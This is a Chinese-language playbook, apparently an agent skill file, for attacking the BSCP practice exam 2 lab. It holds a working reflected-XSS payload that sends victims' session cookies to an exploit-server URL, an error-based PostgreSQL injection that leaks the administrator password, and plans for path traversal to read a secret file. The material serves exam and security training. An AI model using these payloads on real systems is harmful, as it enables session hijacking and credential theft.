---
name: bscp-exam-playbook
description: BSCP 练习考场2（examapps）战斗手册。攻击面地图（博客站+搜索框/Login/forgotpassword/filtered_search/admin_panel）、十九轮实证证伪台账、Stage 1 与 Stage 2 双验证直通链（XSS 六步 + order 注入 CAST 反射提凭据 + admin_panel 计分）、知识纪律。考试交战规划必读。
---

# BSCP 练习考场 2 战斗手册

## 三阶段与判定标准（官方 hints 原文要点）

- Stage 1: 获取**任一用户账号**的访问权（不要求 administrator；SQLi 真提取凭据并登录才算数）
- Stage 2: 用该账号进入 /admin_panel 管理界面（提权或攻破 administrator）
- Stage 3: 用管理功能读服务器文件 /home/carlos/secret，POST /submitSolution（body: answer=<内容>）提交
- 受害用户用 Chromium；服务器出站只允许 Collaborator 与集成 exploit server 回连
- 所有表名、列名、本地文件名都可轻易猜到，手工提取凭据/令牌只需几分钟
- 三阶段按序推进：没拿到用户账号前打 admin 是浪费时间

## 攻击面地图（跨实例结构不变；实例地址见种子）

- `GET /` —— 首页 = 博客文章列表 + 搜索表单（action=/，GET，字段 `find`）。**真查询端点是 `/search_results?find=`**（searchResults.js 转发，JSON 返回且被 eval——JSON 注入 XSS 原语，见 Stage 1 节）
- `/post?postId=N` —— 博客帖详情页（实测无评论表单）
- `/Login`（小写 /login 同页）—— POST csrf+username+password；**参数化已实证，勿再打 SQLi**
- `/forgotpassword` —— POST csrf+username（单字段同时接受用户名或邮箱）；对陌生输入返通用防枚举响应 "Please check your email for a reset password link."
- `/filtered_search` —— "Advanced search" 导航真身；**未登录 302 跳 /login（认证后功能）**。表单：action=/filtered_search，method=GET，无 csrf，**4 字段** `find`(text)/`organize`(select，数字值 Date=5/Author=4/Title=3)/`order`(select，**真实提交值是 ASC/DESC**——Ascending/Descending 是显示文本，传长值直接 500)/`BlogArtist`(select，Any author 起 11 项)。**查询串漏 find 必返 400 "Missing parameter"（第十八轮 5/5 探测作废的根因）——所有请求必须带全 4 字段**。注入位=order（裸拼，见 Stage 2 节）
- `/my-account` —— 未登录 302；登录后 200
- `/admin_panel` —— 非 administrator 401 "Admin interface only available if logged in as an administrator"
- `/analytics` —— **遥测端点（200 空响应），不是应用页面**——勿当攻击面
- 集成 exploit server —— /email 邮件客户端（注意路径是 /email 不是 /email-client）、/exploit 文件托管、Access log 令牌回收

## 证伪台账（多实例实证，勿再重探——重探即浪费窗口）

1. /login SQLi：五载荷（' OR 1=1-- 等）统一 "Invalid username or password"，参数化查询
2. /login time-blind：固有 bcrypt 基线 1.84-2.67s 淹没任何注入时延，5 次武器校准零净延迟
3. 注册面：24+ 路径变体 GET+POST 双 404、exploit server 托管表单 POST 向量死、dir-scan 6000 字典无命中——应用无注册端点
4. administrator 重置：其邮箱不投递到 exploit server /email 客户端（4 次查收全空）
5. 陌生地址重置：通用响应且无投递（防枚举）；/email-client 是 404，真路径是 /email
6. **lab 首页 WAF**：`/?find=` 含字面 `fetch(` 即返 'Potentially dangerous search term'（400）——fetch 系载荷全灭，用 location= 外传结构（已实测放行）
7. find 参数 SQLi：`' OR 1=1--` / `' UNION SELECT NULL--`（1-4 列）全零结果，勿再派（首页路由结论；/filtered_search 的注入位在 order，见 Stage 2 节）
8. order=Ascending 长值：PostgreSQL "syntax error at or near \"Ascending\""——下拉真实值是 ASC/DESC

## Stage 1 已验证直通链（第十六轮全链实测定稿——按序执行，每环勿改结构）

**工具**：exploit-store（托管页，存后自动回读校验）/ exploit-deliver（投递给受害者，**必须带与 store 完全一致的 body，否则覆盖挂载页**）/ exploit-log（**只读** GET /log，victim_only=true 过滤 (Victim) UA）。

1. **构造 XSS 载荷**（已验证绕过 WAF 的唯一结构，勿用 fetch——`fetch(` 字面量触发 lab 首页 WAF 返回 'Potentially dangerous search term'）：
   `XSS = "};location='https://<exploit-域>/x/'+document.cookie;//`
   载荷进 URL 时全量百分号编码（`"`→%22、`}`→%7D、`;`→%3B、`+`→**%2B（漏编码即断链）**、`/`→%2F、`'`→%27）
2. **托管重定向页**（exploit-store，response_file=/exploit）：
   `body = <script>location='https://<lab-域>/?find=<URL 编码后的 XSS>'</script>`
3. **先自测再投递**（自测纪律）：用 browser-visit 访问 `https://<lab-域>/?find=<编码后 XSS>`，然后 exploit-log 查自己的 session 是否落 `/x/`——落了才证明全链通，没落先查编码（%2B 是头号嫌疑）再投递
4. **投递**（exploit-deliver，带同一 body）：受害者（Chromium，UA 含 `(Victim)`）约 1 分钟内访问 /exploit → 被重定向 → XSS 在 lab 域执行 → location 把受害者 session 带到 `/x/`。**2 分钟无访问就再投一次**（节律实测 1-10 分钟波动）
5. **收赃**：exploit-log（filter=/x/ 或 victim_only=true）→ `GET /x/session=<受害者 session>`
6. **会话导入 + Stage 1 判定**（第十六轮引擎自创、已实录）：收赃后用**同一个注入原语把会话装进自己的浏览器**——browser-action 依次 goto：`https://<lab-域>/?find=<URL 编码的 "};document.cookie='session=<赃物>';//>`（注意带前导引号破壳，分号为 ASCII）→ wait 1500ms → goto /my-account（200 且显示 username = Stage 1 达成，同时记下受害者用户名）→ goto /admin_panel（401=受害者非 administrator；200=直接进 Stage 2）
7. **Stage 2 侦察**：同一导入会话下 goto /filtered_search（认证后唯一新增攻击面）——抓参数名与回显结构，找提权向量

**历史教训（第十六轮实录，勿再踩）**：表单 POST 读日志/投递都会重存 responseFile——读日志只走 exploit-log 的 GET /log；浏览器表单提交加不了自定义请求头（X-Forwarded-Host 类投毒必须走 httpx 工具手工构造 POST）。

## Stage 2 已验证直通链（第十九轮全链实测定稿——按序执行）

数据库=PostgreSQL；注入位=`order`（裸拼，错误原文直接回显=error-based oracle）。

1. **基线**（带全 4 字段，漏 find 即 400）：`GET /filtered_search?find=&organize=4&order=ASC&BlogArtist=Any+author` → 200 文章列表
2. **凭据提取一发命中**（CAST 反射）：`order=ASC,(SELECT CAST((SELECT password FROM users WHERE username='administrator') AS int))` → HTTP 500 + 回显 `ERROR: invalid input syntax for type integer: "<密码原文>"`（第十九轮 14:02 实测，明文非哈希，**无需 hashcrack**）。载荷全量 URL 编码。提取其他值同构替换子查询即可
3. **administrator 登录**：POST /login（表单字段 csrf/username/password，浏览器带 csrf 自动）→ 302 跳 `/my-account?id=administrator`，页面显示 "Your username is: administrator" = 登录成功 → **save_session 具名会话（如 admin）**
4. **Stage 2 计分事件：带 admin 会话 GET /admin_panel → 200**——注意**光登录不计分**（第十九轮 14:15 登录成功后平台仍 1/3），必须访问 admin_panel 落地计分
5. **Stage 3 侦察**（同会话）：/admin_panel 抓全部链接/表单/脚本找文件读取类功能（预览/下载 path/filename/file 参数；练习场惯例：删除用户流程 JS 弹窗会显示 /files/users/<username>/ 类真实路径）→ 读 /home/carlos/secret（直读或按参数形态穿越）→ POST /submitSolution（body: answer=<原文词面>，禁改写禁截断）

## Stage 3 要点（第二十轮侦察实证，穿越未打通）

- **admin_panel 无文件读取表单**（8 链接：removeuser?username=X、/filtered_search、/my-account?id=…；removeuser 是罐头响应无路径泄露，勿再碰——也守不删用户纪律）
- **应用级文件服务端点：`GET /image/<文件名>`**（第二十轮 T6 实测探明）；Stage 3 = 对它做路径穿越读 /home/carlos/secret。第二十轮窗口耗尽前未打通（单/双编码 `../` 系列全 404，nginx off-by-slash / merge_slashes 类变形未及验证）——下一轮从这里继续，先验证 `/image/<正常文件名>` 的 200 基线再打穿越
- secret 原文逐字记录（尾部换行/不可见字符都算词面）；提交 POST /submitSolution（body: answer=<原文词面>）响应含 correct/true/success 即 Stage 3 达成

## 知识纪律（BUG-23 教训，最高优先级元规则）

- **未验证的断言不是事实**：worker 的"应该/想必/已成功"叙事在证据落盘前一律当假设处理
- 种子/黑板里的路线若标注"已验证"，必带证据文件名与时间戳；否则先单发验证再铺链
- 一次证伪胜过三次乐观重试：路线死了立即换路，勿在死路上烧重派预算
- 意外响应当场对照攻击面地图重新归类，勿按旧计划惯性推进
